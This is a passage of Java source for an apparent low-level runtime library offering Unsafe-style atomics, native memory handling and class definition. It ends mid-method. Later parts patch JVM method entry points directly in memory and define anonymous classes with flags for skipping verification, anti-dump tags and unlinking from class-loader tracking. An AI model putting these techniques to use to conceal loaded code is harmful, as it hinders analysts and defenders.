    public static final short directGetAndSetObjShort(Object o, long off, short val)
    {
        short cur;
        do { cur = directGetObjShortVolatile(o, off); } while (!directCasObjShort(o, off, cur, val));
        return cur;
    }

    public static final char directGetAndSetObjChar(Object o, long off, char val)
    {
        return (char) directGetAndSetObjShort(o, off, (short) val);
    }

    public static final float directGetAndSetObjFloat(Object o, long off, float val)
    {
        return Float.intBitsToFloat(directGetAndSetObjInt(o, off, Float.floatToRawIntBits(val)));
    }

    public static final double directGetAndSetObjDouble(Object o, long off, double val)
    {
        return Double.longBitsToDouble(directGetAndSetObjLong(o, off, Double.doubleToRawLongBits(val)));
    }

    public static final Object directGetAndSetReference(Object o, long off, Object val)
    {
        Object cur;
        do { cur = directGetReferenceVolatile(o, off); } while (!directCasReference(o, off, cur, val));
        return cur;
    }

    public static final int directGetAndSetObjIntAcquire(Object o, long off, int val) { return directGetAndSetObjInt(o, off, val); }
    public static final int directGetAndSetObjIntRelease(Object o, long off, int val) { return directGetAndSetObjInt(o, off, val); }
    public static final long directGetAndSetObjLongAcquire(Object o, long off, long val) { return directGetAndSetObjLong(o, off, val); }
    public static final long directGetAndSetObjLongRelease(Object o, long off, long val) { return directGetAndSetObjLong(o, off, val); }
    public static final byte directGetAndSetObjByteAcquire(Object o, long off, byte val) { return directGetAndSetObjByte(o, off, val); }
    public static final byte directGetAndSetObjByteRelease(Object o, long off, byte val) { return directGetAndSetObjByte(o, off, val); }
    public static final boolean directGetAndSetObjBooleanAcquire(Object o, long off, boolean val) { return directGetAndSetObjBoolean(o, off, val); }
    public static final boolean directGetAndSetObjBooleanRelease(Object o, long off, boolean val) { return directGetAndSetObjBoolean(o, off, val); }
    public static final short directGetAndSetObjShortAcquire(Object o, long off, short val) { return directGetAndSetObjShort(o, off, val); }
    public static final short directGetAndSetObjShortRelease(Object o, long off, short val) { return directGetAndSetObjShort(o, off, val); }
    public static final char directGetAndSetObjCharAcquire(Object o, long off, char val) { return directGetAndSetObjChar(o, off, val); }
    public static final char directGetAndSetObjCharRelease(Object o, long off, char val) { return directGetAndSetObjChar(o, off, val); }
    public static final float directGetAndSetObjFloatAcquire(Object o, long off, float val) { return directGetAndSetObjFloat(o, off, val); }
    public static final float directGetAndSetObjFloatRelease(Object o, long off, float val) { return directGetAndSetObjFloat(o, off, val); }
    public static final double directGetAndSetObjDoubleAcquire(Object o, long off, double val) { return directGetAndSetObjDouble(o, off, val); }
    public static final double directGetAndSetObjDoubleRelease(Object o, long off, double val) { return directGetAndSetObjDouble(o, off, val); }
    public static final Object directGetAndSetReferenceAcquire(Object o, long off, Object val) { return directGetAndSetReference(o, off, val); }
    public static final Object directGetAndSetReferenceRelease(Object o, long off, Object val) { return directGetAndSetReference(o, off, val); }



    public static final byte directGetAndAddObjByte(Object o, long off, byte delta)
    {
        byte cur;
        do { cur = directGetObjByteVolatile(o, off); } while (!directCasObjByte(o, off, cur, (byte) (cur + delta)));
        return cur;
    }

    public static final short directGetAndAddObjShort(Object o, long off, short delta)
    {
        short cur;
        do { cur = directGetObjShortVolatile(o, off); } while (!directCasObjShort(o, off, cur, (short) (cur + delta)));
        return cur;
    }

    public static final char directGetAndAddObjChar(Object o, long off, char delta)
    {
        char cur;
        do { cur = directGetObjCharVolatile(o, off); } while (!directCasObjChar(o, off, cur, (char) (cur + delta)));
        return cur;
    }

    public static final float directGetAndAddObjFloat(Object o, long off, float delta)
    {
        int curBits;
        float cur;
        do
        {
            curBits = directGetObjIntVolatile(o, off);
            cur = Float.intBitsToFloat(curBits);
        } while (!directCasObjInt(o, off, curBits, Float.floatToRawIntBits(cur + delta)));
        return cur;
    }

    public static final double directGetAndAddObjDouble(Object o, long off, double delta)
    {
        long curBits;
        double cur;
        do
        {
            curBits = directGetObjLongVolatile(o, off);
            cur = Double.longBitsToDouble(curBits);
        } while (!directCasObjLong(o, off, curBits, Double.doubleToRawLongBits(cur + delta)));
        return cur;
    }

    public static final int directGetAndAddObjIntAcquire(Object o, long off, int delta) { return directGetAndAddObjInt(o, off, delta); }
    public static final int directGetAndAddObjIntRelease(Object o, long off, int delta) { return directGetAndAddObjInt(o, off, delta); }
    public static final long directGetAndAddObjLongAcquire(Object o, long off, long delta) { return directGetAndAddObjLong(o, off, delta); }
    public static final long directGetAndAddObjLongRelease(Object o, long off, long delta) { return directGetAndAddObjLong(o, off, delta); }
    public static final byte directGetAndAddObjByteAcquire(Object o, long off, byte delta) { return directGetAndAddObjByte(o, off, delta); }
    public static final byte directGetAndAddObjByteRelease(Object o, long off, byte delta) { return directGetAndAddObjByte(o, off, delta); }
    public static final short directGetAndAddObjShortAcquire(Object o, long off, short delta) { return directGetAndAddObjShort(o, off, delta); }
    public static final short directGetAndAddObjShortRelease(Object o, long off, short delta) { return directGetAndAddObjShort(o, off, delta); }
    public static final char directGetAndAddObjCharAcquire(Object o, long off, char delta) { return directGetAndAddObjChar(o, off, delta); }
    public static final char directGetAndAddObjCharRelease(Object o, long off, char delta) { return directGetAndAddObjChar(o, off, delta); }
    public static final float directGetAndAddObjFloatAcquire(Object o, long off, float delta) { return directGetAndAddObjFloat(o, off, delta); }
    public static final float directGetAndAddObjFloatRelease(Object o, long off, float delta) { return directGetAndAddObjFloat(o, off, delta); }
    public static final double directGetAndAddObjDoubleAcquire(Object o, long off, double delta) { return directGetAndAddObjDouble(o, off, delta); }
    public static final double directGetAndAddObjDoubleRelease(Object o, long off, double delta) { return directGetAndAddObjDouble(o, off, delta); }



    public static final int directGetAndBitwiseOrObjInt(Object o, long off, int mask)
    {
        int cur = directGetObjIntVolatile(o, off);
        for (;;)
        {
            int witness = directCompareAndExchangeObjInt(o, off, cur, cur | mask);
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final int directGetAndBitwiseAndObjInt(Object o, long off, int mask)
    {
        int cur = directGetObjIntVolatile(o, off);
        for (;;)
        {
            int witness = directCompareAndExchangeObjInt(o, off, cur, cur & mask);
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final int directGetAndBitwiseXorObjInt(Object o, long off, int mask)
    {
        int cur = directGetObjIntVolatile(o, off);
        for (;;)
        {
            int witness = directCompareAndExchangeObjInt(o, off, cur, cur ^ mask);
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final long directGetAndBitwiseOrObjLong(Object o, long off, long mask)
    {
        long cur = directGetObjLongVolatile(o, off);
        for (;;)
        {
            long witness = directCompareAndExchangeObjLong(o, off, cur, cur | mask);
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final long directGetAndBitwiseAndObjLong(Object o, long off, long mask)
    {
        long cur = directGetObjLongVolatile(o, off);
        for (;;)
        {
            long witness = directCompareAndExchangeObjLong(o, off, cur, cur & mask);
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final long directGetAndBitwiseXorObjLong(Object o, long off, long mask)
    {
        long cur = directGetObjLongVolatile(o, off);
        for (;;)
        {
            long witness = directCompareAndExchangeObjLong(o, off, cur, cur ^ mask);
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final byte directGetAndBitwiseOrObjByte(Object o, long off, byte mask)
    {
        byte cur = directGetObjByteVolatile(o, off);
        for (;;)
        {
            byte witness = directCompareAndExchangeObjByte(o, off, cur, (byte) (cur | mask));
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final byte directGetAndBitwiseAndObjByte(Object o, long off, byte mask)
    {
        byte cur = directGetObjByteVolatile(o, off);
        for (;;)
        {
            byte witness = directCompareAndExchangeObjByte(o, off, cur, (byte) (cur & mask));
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final byte directGetAndBitwiseXorObjByte(Object o, long off, byte mask)
    {
        byte cur = directGetObjByteVolatile(o, off);
        for (;;)
        {
            byte witness = directCompareAndExchangeObjByte(o, off, cur, (byte) (cur ^ mask));
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final boolean directGetAndBitwiseOrObjBoolean(Object o, long off, boolean mask)
    {
        return directGetAndBitwiseOrObjByte(o, off, mask ? (byte) 1 : (byte) 0) != 0;
    }

    public static final boolean directGetAndBitwiseAndObjBoolean(Object o, long off, boolean mask)
    {
        return directGetAndBitwiseAndObjByte(o, off, mask ? (byte) 1 : (byte) 0) != 0;
    }

    public static final boolean directGetAndBitwiseXorObjBoolean(Object o, long off, boolean mask)
    {
        return directGetAndBitwiseXorObjByte(o, off, mask ? (byte) 1 : (byte) 0) != 0;
    }

    public static final short directGetAndBitwiseOrObjShort(Object o, long off, short mask)
    {
        short cur = directGetObjShortVolatile(o, off);
        for (;;)
        {
            short witness = directCompareAndExchangeObjShort(o, off, cur, (short) (cur | mask));
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final short directGetAndBitwiseAndObjShort(Object o, long off, short mask)
    {
        short cur = directGetObjShortVolatile(o, off);
        for (;;)
        {
            short witness = directCompareAndExchangeObjShort(o, off, cur, (short) (cur & mask));
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final short directGetAndBitwiseXorObjShort(Object o, long off, short mask)
    {
        short cur = directGetObjShortVolatile(o, off);
        for (;;)
        {
            short witness = directCompareAndExchangeObjShort(o, off, cur, (short) (cur ^ mask));
            if (witness == cur) return cur;
            cur = witness;
        }
    }

    public static final char directGetAndBitwiseOrObjChar(Object o, long off, char mask)
    {
        return (char) directGetAndBitwiseOrObjShort(o, off, (short) mask);
    }

    public static final char directGetAndBitwiseAndObjChar(Object o, long off, char mask)
    {
        return (char) directGetAndBitwiseAndObjShort(o, off, (short) mask);
    }

    public static final char directGetAndBitwiseXorObjChar(Object o, long off, char mask)
    {
        return (char) directGetAndBitwiseXorObjShort(o, off, (short) mask);
    }

    public static final boolean directGetAndBitwiseOrObjBooleanAcquire(Object o, long off, boolean mask) { return directGetAndBitwiseOrObjBoolean(o, off, mask); }
    public static final boolean directGetAndBitwiseOrObjBooleanRelease(Object o, long off, boolean mask) { return directGetAndBitwiseOrObjBoolean(o, off, mask); }
    public static final boolean directGetAndBitwiseAndObjBooleanAcquire(Object o, long off, boolean mask) { return directGetAndBitwiseAndObjBoolean(o, off, mask); }
    public static final boolean directGetAndBitwiseAndObjBooleanRelease(Object o, long off, boolean mask) { return directGetAndBitwiseAndObjBoolean(o, off, mask); }
    public static final boolean directGetAndBitwiseXorObjBooleanAcquire(Object o, long off, boolean mask) { return directGetAndBitwiseXorObjBoolean(o, off, mask); }
    public static final boolean directGetAndBitwiseXorObjBooleanRelease(Object o, long off, boolean mask) { return directGetAndBitwiseXorObjBoolean(o, off, mask); }
    public static final byte directGetAndBitwiseOrObjByteAcquire(Object o, long off, byte mask) { return directGetAndBitwiseOrObjByte(o, off, mask); }
    public static final byte directGetAndBitwiseOrObjByteRelease(Object o, long off, byte mask) { return directGetAndBitwiseOrObjByte(o, off, mask); }
    public static final byte directGetAndBitwiseAndObjByteAcquire(Object o, long off, byte mask) { return directGetAndBitwiseAndObjByte(o, off, mask); }
    public static final byte directGetAndBitwiseAndObjByteRelease(Object o, long off, byte mask) { return directGetAndBitwiseAndObjByte(o, off, mask); }
    public static final byte directGetAndBitwiseXorObjByteAcquire(Object o, long off, byte mask) { return directGetAndBitwiseXorObjByte(o, off, mask); }
    public static final byte directGetAndBitwiseXorObjByteRelease(Object o, long off, byte mask) { return directGetAndBitwiseXorObjByte(o, off, mask); }
    public static final short directGetAndBitwiseOrObjShortAcquire(Object o, long off, short mask) { return directGetAndBitwiseOrObjShort(o, off, mask); }
    public static final short directGetAndBitwiseOrObjShortRelease(Object o, long off, short mask) { return directGetAndBitwiseOrObjShort(o, off, mask); }
    public static final short directGetAndBitwiseAndObjShortAcquire(Object o, long off, short mask) { return directGetAndBitwiseAndObjShort(o, off, mask); }
    public static final short directGetAndBitwiseAndObjShortRelease(Object o, long off, short mask) { return directGetAndBitwiseAndObjShort(o, off, mask); }
    public static final short directGetAndBitwiseXorObjShortAcquire(Object o, long off, short mask) { return directGetAndBitwiseXorObjShort(o, off, mask); }
    public static final short directGetAndBitwiseXorObjShortRelease(Object o, long off, short mask) { return directGetAndBitwiseXorObjShort(o, off, mask); }
    public static final char directGetAndBitwiseOrObjCharAcquire(Object o, long off, char mask) { return directGetAndBitwiseOrObjChar(o, off, mask); }
    public static final char directGetAndBitwiseOrObjCharRelease(Object o, long off, char mask) { return directGetAndBitwiseOrObjChar(o, off, mask); }
    public static final char directGetAndBitwiseAndObjCharAcquire(Object o, long off, char mask) { return directGetAndBitwiseAndObjChar(o, off, mask); }
    public static final char directGetAndBitwiseAndObjCharRelease(Object o, long off, char mask) { return directGetAndBitwiseAndObjChar(o, off, mask); }
    public static final char directGetAndBitwiseXorObjCharAcquire(Object o, long off, char mask) { return directGetAndBitwiseXorObjChar(o, off, mask); }
    public static final char directGetAndBitwiseXorObjCharRelease(Object o, long off, char mask) { return directGetAndBitwiseXorObjChar(o, off, mask); }
    public static final int directGetAndBitwiseOrObjIntAcquire(Object o, long off, int mask) { return directGetAndBitwiseOrObjInt(o, off, mask); }
    public static final int directGetAndBitwiseOrObjIntRelease(Object o, long off, int mask) { return directGetAndBitwiseOrObjInt(o, off, mask); }
    public static final int directGetAndBitwiseAndObjIntAcquire(Object o, long off, int mask) { return directGetAndBitwiseAndObjInt(o, off, mask); }
    public static final int directGetAndBitwiseAndObjIntRelease(Object o, long off, int mask) { return directGetAndBitwiseAndObjInt(o, off, mask); }
    public static final int directGetAndBitwiseXorObjIntAcquire(Object o, long off, int mask) { return directGetAndBitwiseXorObjInt(o, off, mask); }
    public static final int directGetAndBitwiseXorObjIntRelease(Object o, long off, int mask) { return directGetAndBitwiseXorObjInt(o, off, mask); }
    public static final long directGetAndBitwiseOrObjLongAcquire(Object o, long off, long mask) { return directGetAndBitwiseOrObjLong(o, off, mask); }
    public static final long directGetAndBitwiseOrObjLongRelease(Object o, long off, long mask) { return directGetAndBitwiseOrObjLong(o, off, mask); }
    public static final long directGetAndBitwiseAndObjLongAcquire(Object o, long off, long mask) { return directGetAndBitwiseAndObjLong(o, off, mask); }
    public static final long directGetAndBitwiseAndObjLongRelease(Object o, long off, long mask) { return directGetAndBitwiseAndObjLong(o, off, mask); }
    public static final long directGetAndBitwiseXorObjLongAcquire(Object o, long off, long mask) { return directGetAndBitwiseXorObjLong(o, off, mask); }
    public static final long directGetAndBitwiseXorObjLongRelease(Object o, long off, long mask) { return directGetAndBitwiseXorObjLong(o, off, mask); }



    public static final long directReallocateMemory(long address, long bytes)
    {
        if (bytes < 0L) throw new IllegalArgumentException("Negative size: " + bytes);
        if (bytes == 0L)
        {
            directFreeMemory(address);
            return 0L;
        }
        if (address == 0L)
        {
            return directAllocateMemory(bytes);
        }
        HeapApi heap = HEAP;
        Long oldKey = Long.valueOf(address);
        if (heap != null && SYSCALL != null && DIRECT_HEAP_PTRS.contains(oldKey))
        {
            if (heap.rtlReAlloc != 0L)
            {
                long newPtr = invokeNative(heap.rtlReAlloc, heap.processHeap, 0L, address, bytes);
                if (newPtr != 0L)
                {
                    if (newPtr != address)
                    {
                        DIRECT_HEAP_PTRS.remove(oldKey);
                        DIRECT_HEAP_PTRS.add(Long.valueOf(newPtr));
                    }
                    return newPtr;
                }
            }
            if (heap.rtlSize != 0L)
            {
                long oldSize = invokeNative(heap.rtlSize, heap.processHeap, 0L, address, 0L);
                if (oldSize >= 0L)
                {
                    long fresh = directAllocateMemory(bytes);
                    if (fresh != 0L)
                    {
                        directCopyMemory(null, address, null, fresh, Math.min(oldSize, bytes));
                        directFreeMemory(address);
                        return fresh;
                    }
                }
            }
        }
        long fresh = directAllocateMemory(bytes);
        if (fresh != 0L)
        {
            ByteBuffer pinned = PINNED_BUFFERS.get(oldKey);
            if (pinned != null)
            {
                directCopyMemory(null, address, null, fresh, Math.min((long) pinned.capacity(), bytes));
                directFreeMemory(address);
            }
        }
        return fresh;
    }

    public static final void directCopyMemory(long srcAddress, long dstAddress, long bytes)
    {
        directCopyMemory(null, srcAddress, null, dstAddress, bytes);
    }

    public static final void directSetMemory(Object o, long offset, long bytes, byte val)
    {
        if (bytes <= 0L) return;
        if (o == null)
        {
            directSetMemory(offset, bytes, val);
            return;
        }
        if (X64_STUBS_INSTALLED)
        {
            long pattern = (val & 0xFFL) * 0x0101010101010101L;
            long i = 0L;
            for (; i + 8L <= bytes; i += 8L) directPutObjLong(o, offset + i, pattern);
            for (; i < bytes; i++) directPutObjByte(o, offset + i, val);
            return;
        }
        for (long i = 0L; i < bytes; i++) directPutObjByte(o, offset + i, val);
    }

    public static final void directCopySwapMemory(
            Object srcBase, long srcOff, Object dstBase, long dstOff, long bytes, long elemSize)
    {
        if (bytes <= 0L) return;
        if (elemSize != 2L && elemSize != 4L && elemSize != 8L)
        {
            throw new IllegalArgumentException("elemSize must be 2, 4, or 8: " + elemSize);
        }
        if ((bytes % elemSize) != 0L)
        {
            throw new IllegalArgumentException("bytes must be a multiple of elemSize");
        }
        boolean backward = (srcBase == dstBase && dstOff > srcOff && dstOff < srcOff + bytes);
        if (elemSize == 2L)
        {
            if (backward)
            {
                for (long i = bytes - 2L; i >= 0L; i -= 2L)
                {
                    short v = Short.reverseBytes(srcBase == null ? directGetShort(srcOff + i) : directGetObjShort(srcBase, srcOff + i));
                    if (dstBase == null) directPutShort(dstOff + i, v); else directPutObjShort(dstBase, dstOff + i, v);
                }
            } else
            {
                for (long i = 0L; i < bytes; i += 2L)
                {
                    short v = Short.reverseBytes(srcBase == null ? directGetShort(srcOff + i) : directGetObjShort(srcBase, srcOff + i));
                    if (dstBase == null) directPutShort(dstOff + i, v); else directPutObjShort(dstBase, dstOff + i, v);
                }
            }
        } else if (elemSize == 4L)
        {
            if (backward)
            {
                for (long i = bytes - 4L; i >= 0L; i -= 4L)
                {
                    int v = Integer.reverseBytes(srcBase == null ? directGetInt(srcOff + i) : directGetObjInt(srcBase, srcOff + i));
                    if (dstBase == null) directPutInt(dstOff + i, v); else directPutObjInt(dstBase, dstOff + i, v);
                }
            } else
            {
                for (long i = 0L; i < bytes; i += 4L)
                {
                    int v = Integer.reverseBytes(srcBase == null ? directGetInt(srcOff + i) : directGetObjInt(srcBase, srcOff + i));
                    if (dstBase == null) directPutInt(dstOff + i, v); else directPutObjInt(dstBase, dstOff + i, v);
                }
            }
        } else
        {
            if (backward)
            {
                for (long i = bytes - 8L; i >= 0L; i -= 8L)
                {
                    long v = Long.reverseBytes(srcBase == null ? directGetLong(srcOff + i) : directGetObjLong(srcBase, srcOff + i));
                    if (dstBase == null) directPutLong(dstOff + i, v); else directPutObjLong(dstBase, dstOff + i, v);
                }
            } else
            {
                for (long i = 0L; i < bytes; i += 8L)
                {
                    long v = Long.reverseBytes(srcBase == null ? directGetLong(srcOff + i) : directGetObjLong(srcBase, srcOff + i));
                    if (dstBase == null) directPutLong(dstOff + i, v); else directPutObjLong(dstBase, dstOff + i, v);
                }
            }
        }
    }

    public static final void directCopySwapMemory(long srcAddr, long dstAddr, long bytes, long elemSize)
    {
        directCopySwapMemory(null, srcAddr, null, dstAddr, bytes, elemSize);
    }

    public static final short directGetShortUnaligned(Object o, long off)
    {
        return o == null ? directGetShort(off) : directGetObjShort(o, off);
    }

    public static final short directGetShortUnaligned(Object o, long off, boolean bigEndian)
    {
        short v = directGetShortUnaligned(o, off);
        return (bigEndian != directIsBigEndian()) ? Short.reverseBytes(v) : v;
    }

    public static final void directPutShortUnaligned(Object o, long off, short val)
    {
        if (o == null) directPutShort(off, val); else directPutObjShort(o, off, val);
    }

    public static final void directPutShortUnaligned(Object o, long off, short val, boolean bigEndian)
    {
        short v = (bigEndian != directIsBigEndian()) ? Short.reverseBytes(val) : val;
        directPutShortUnaligned(o, off, v);
    }

    public static final char directGetCharUnaligned(Object o, long off)
    {
        return (char) directGetShortUnaligned(o, off);
    }

    public static final char directGetCharUnaligned(Object o, long off, boolean bigEndian)
    {
        return (char) directGetShortUnaligned(o, off, bigEndian);
    }

    public static final void directPutCharUnaligned(Object o, long off, char val)
    {
        directPutShortUnaligned(o, off, (short) val);
    }

    public static final void directPutCharUnaligned(Object o, long off, char val, boolean bigEndian)
    {
        directPutShortUnaligned(o, off, (short) val, bigEndian);
    }

    public static final int directGetIntUnaligned(Object o, long off)
    {
        return o == null ? directGetInt(off) : directGetObjInt(o, off);
    }

    public static final int directGetIntUnaligned(Object o, long off, boolean bigEndian)
    {
        int v = directGetIntUnaligned(o, off);
        return (bigEndian != directIsBigEndian()) ? Integer.reverseBytes(v) : v;
    }

    public static final void directPutIntUnaligned(Object o, long off, int val)
    {
        if (o == null) directPutInt(off, val); else directPutObjInt(o, off, val);
    }

    public static final void directPutIntUnaligned(Object o, long off, int val, boolean bigEndian)
    {
        int v = (bigEndian != directIsBigEndian()) ? Integer.reverseBytes(val) : val;
        directPutIntUnaligned(o, off, v);
    }

    public static final long directGetLongUnaligned(Object o, long off)
    {
        return o == null ? directGetLong(off) : directGetObjLong(o, off);
    }

    public static final long directGetLongUnaligned(Object o, long off, boolean bigEndian)
    {
        long v = directGetLongUnaligned(o, off);
        return (bigEndian != directIsBigEndian()) ? Long.reverseBytes(v) : v;
    }

    public static final void directPutLongUnaligned(Object o, long off, long val)
    {
        if (o == null) directPutLong(off, val); else directPutObjLong(o, off, val);
    }

    public static final void directPutLongUnaligned(Object o, long off, long val, boolean bigEndian)
    {
        long v = (bigEndian != directIsBigEndian()) ? Long.reverseBytes(val) : val;
        directPutLongUnaligned(o, off, v);
    }



    @SuppressWarnings("unchecked")
    private static final <T extends Throwable> void sneakyThrowInternal(Throwable t) throws T
    {
        throw (T) t;
    }

    public static final void directThrowException(Throwable t)
    {
        if (t == null) throw new NullPointerException();
        boot_DirectMemory$$Lambda$0.<RuntimeException>sneakyThrowInternal(t);
    }

    public static final void directUnpark(Object thread)
    {
        if (thread instanceof Thread)
        {
            LockSupport.unpark((Thread) thread);
        }
    }

    public static final void directPark(boolean isAbsolute, long time)
    {
        if (time == 0L && !isAbsolute)
        {
            LockSupport.park();
        } else if (isAbsolute)
        {
            LockSupport.parkUntil(time);
        } else
        {
            LockSupport.parkNanos(time);
        }
    }

    public static final Object directAllocateUninitializedArray(Class<?> componentType, int length)
    {
        if (componentType == null) throw new IllegalArgumentException("Component type is null");
        if (!componentType.isPrimitive()) throw new IllegalArgumentException("Component type is not primitive: " + componentType);
        if (length < 0) throw new IllegalArgumentException("Negative length: " + length);
        return Array.newInstance(componentType, length);
    }

    public static final void directInvokeCleaner(ByteBuffer directBuffer)
    {
        if (directBuffer == null || !directBuffer.isDirect())
        {
            throw new IllegalArgumentException("buffer is not direct");
        }
        if (!CLEANER_INIT_DONE)
        {
            try
            {
                Class<?> dbCls = Class.forName("sun.nio.ch.DirectBuffer");
                Class<?> cleanerCls = Class.forName("jdk.internal.ref.Cleaner");
                MH_DIRECT_BUF_CLEANER = TRUSTED_LOOKUP.findVirtual(dbCls, "cleaner", MethodType.methodType(cleanerCls));
                MH_DIRECT_BUF_ATTACHMENT = TRUSTED_LOOKUP.findVirtual(dbCls, "attachment", MethodType.methodType(Object.class));
                MH_CLEANER_CLEAN = TRUSTED_LOOKUP.findVirtual(cleanerCls, "clean", MethodType.methodType(void.class));
            } catch (Throwable ignored)
            {
            } finally
            {
                CLEANER_INIT_DONE = true;
            }
        }
        MethodHandle mhAtt = MH_DIRECT_BUF_ATTACHMENT;
        MethodHandle mhGet = MH_DIRECT_BUF_CLEANER;
        MethodHandle mhClean = MH_CLEANER_CLEAN;
        if (mhAtt != null && mhGet != null && mhClean != null)
        {
            try
            {
                if (mhAtt.invoke(directBuffer) != null)
                {
                    throw new IllegalArgumentException("duplicate or slice direct buffer cannot be cleaned");
                }
                Object cleaner = mhGet.invoke(directBuffer);
                if (cleaner != null)
                {
                    mhClean.invoke(cleaner);
                }
            } catch (IllegalArgumentException e)
            {
                throw e;
            } catch (Throwable t)
            {
                directThrowException(t);
            }
        }
    }

    public static final Class<?> directDefineClass(
            String name, byte[] b, int off, int len, ClassLoader loader, ProtectionDomain pd)
    {
        if (b == null) throw new NullPointerException();
        if (loader != null)
        {
            try
            {
                MethodHandle mh = MH_CL_DEFINE_CLASS;
                if (mh == null)
                {
                    mh = TRUSTED_LOOKUP.findVirtual(
                            ClassLoader.class,
                            "defineClass",
                            MethodType.methodType(Class.class, String.class, byte[].class, int.class, int.class, ProtectionDomain.class));
                    MH_CL_DEFINE_CLASS = mh;
                }
                return (Class<?>) mh.invoke(loader, name, b, off, len, pd);
            } catch (Throwable t)
            {
                directThrowException(t);
            }
        }
        Object iu = OPTIONAL_INTERNAL_UNSAFE;
        if (iu != null)
        {
            try
            {
                MethodHandle mh = TRUSTED_LOOKUP.findVirtual(
                        iu.getClass(),
                        "defineClass",
                        MethodType.methodType(Class.class, String.class, byte[].class, int.class, int.class, ClassLoader.class, ProtectionDomain.class));
                return (Class<?>) mh.invoke(iu, name, b, off, len, null, pd);
            } catch (Throwable t)
            {
                directThrowException(t);
            }
        }
        throw new UnsupportedOperationException("No bootstrap class-definer available for null loader");
    }





    public static final int ANON_NESTMATE              = 0x0001;
    public static final int ANON_STRONG_CLD            = 0x0002;
    public static final int ANON_ACCESS_VM_ANNOTATIONS = 0x0004;
    public static final int ANON_INITIALIZE            = 0x0008;
    public static final int ANON_SKIP_VERIFY           = 0x0010;
    public static final int ANON_UNLINK_CLD            = 0x0020;
    public static final int ANON_ANTIDUMP_FIELD        = 0x0040;
    public static final int ANON_ANTIDUMP_TAGS         = 0x0080;
    public static final int ANON_STRIP_DEBUG           = 0x0100;
    public static final int ANON_STRONG_RETAIN         = 0x0200;
    public static final int ANON_NO_HIDDEN_FLAG        = 0x0400;
    public static final int ANON_HOT_PATCHABLE         = 0x0800;

    private static final int TIER0_OP_GET_REFS         = -1;
    private static final int TIER0_OP_DEOPT_CLASS      = -2;
    private static final int TIER0_OP_UNLINK_CLD       = -3;

    private static final String TIER0_DESC =
            "(Ljava/lang/Class;JJILjava/lang/Object;ILjava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;";
    private static final Set<Class<?>> TIER0_RETAINED_CLASSES = ConcurrentHashMap.newKeySet();
    private static final java.util.concurrent.atomic.AtomicLong TIER0_PATCH_SEQ =
            new java.util.concurrent.atomic.AtomicLong(1L);

    private static volatile long TIER0_JNI_ENTRY;
    private static volatile boolean TIER0_BOUND;

    private static native Object nTier0Call(
            Class<?> hostOrTarget, long namePtr, long bufPtr, int lenOrOp,
            Object pd, int flags, Object classData, Object hostLoader);

    public static final synchronized void bindTier0Entry(long jniFn)
    {
        if (jniFn == 0L) return;
        TIER0_JNI_ENTRY = jniFn;
        Scaffold sc = SCAFFOLD;
        VmLayout vm = VM;
        if (sc == null || vm == null || vm.selfKlass == 0L || vm.methodSize <= 0L) return;
        long m = vm.findMethodInSelf(sc, "nTier0Call", TIER0_DESC);
        if (!isPlausiblePtr(m)) return;
        long prev = sc.getLong(m + vm.methodSize);
        if (prev != jniFn)
        {
            if (vm.methodCodeOffset > 0L) sc.putLong(m + vm.methodCodeOffset, 0L);
            if (vm.methodAdapterOffset > 0L && vm.methodFromCompiledEntryOffset > 0L)
            {
                long adp = sc.getLong(m + vm.methodAdapterOffset);
                if (isPlausiblePtr(adp))
                {
                    long c2i = sc.getLong(adp + vm.adapterC2iEntryOffset);
                    if (c2i != 0L) sc.putLong(m + vm.methodFromCompiledEntryOffset, c2i);
                }
            }
            if (vm.methodI2iEntryOffset > 0L && vm.methodFromInterpretedEntryOffset > 0L)
            {
                long i2i = sc.getLong(m + vm.methodI2iEntryOffset);
                if (i2i != 0L) sc.putLong(m + vm.methodFromInterpretedEntryOffset, i2i);
            }
            sc.putLong(m + vm.methodSize, jniFn);
            sc.putLong(m + vm.methodSize + 8L, 0L);
            sc.fullFence();
        }
        TIER0_BOUND = true;
    }

    private static final boolean ensureTier0Bound()
    {
        if (TIER0_BOUND) return true;
        long cached = TIER0_JNI_ENTRY;
        if (cached != 0L)
        {
            bindTier0Entry(cached);
            if (TIER0_BOUND) return true;
        }
        long ctl = boot_AliceHotSpot$$Lambda$0.LAST_CTL_FN;
        if (ctl != 0L)
        {
            long fn = boot_AliceHotSpot$$Lambda$0.invokeNative(ctl, 80L, 1L, 0L, 0L);
            if (fn != 0L)
            {
                bindTier0Entry(fn);
                return TIER0_BOUND;
            }
        }
        return false;
    }

    public static final boolean isTier0Ready()
    {
        return ensureTier0Bound();
    }

    public static final Class<?> directDefineAnonymousClass(Class<?> hostClass, byte[] data, Object[] cpPatches)
    {
        return directDefineAnonymousClass(
                hostClass, data, cpPatches,
                ANON_NESTMATE | ANON_STRONG_CLD | ANON_INITIALIZE
                        | ANON_UNLINK_CLD | ANON_STRIP_DEBUG | ANON_ANTIDUMP_TAGS,
                null, null);
    }

    public static final Class<?> directDefineAnonymousClass(
            Class<?> hostClass, byte[] data, Object[] cpPatches, int flags, Object classData)
    {
        return directDefineAnonymousClass(hostClass, data, cpPatches, flags, classData, null);
    }

    public static final Class<?> directDefineAnonymousClass(
            Class<?> hostClass, byte[] data, Object[] cpPatches, int flags, Object classData, ProtectionDomain pd)
    {
        if (hostClass == null || data == null) throw new NullPointerException();
        if (!ensureTier0Bound())
        {
            throw new IllegalStateException("Tier-0 native pipeline is not bound");
        }
        boolean stripDebug = (flags & ANON_STRIP_DEBUG) != 0;
        boolean needInit = (flags & ANON_INITIALIZE) != 0;
        boolean strongRetain = (flags & ANON_STRONG_RETAIN) != 0;
        boolean antiField = (flags & ANON_ANTIDUMP_FIELD) != 0;
        boolean antiTags = (flags & ANON_ANTIDUMP_TAGS) != 0;
        boolean hotPatchable = (flags & ANON_HOT_PATCHABLE) != 0;

        String[] nameHolder = new String[1];
        ArrayList<Integer> refPatchCpIdx = new ArrayList<>();
        ArrayList<Object> refPatchValues = new ArrayList<>();
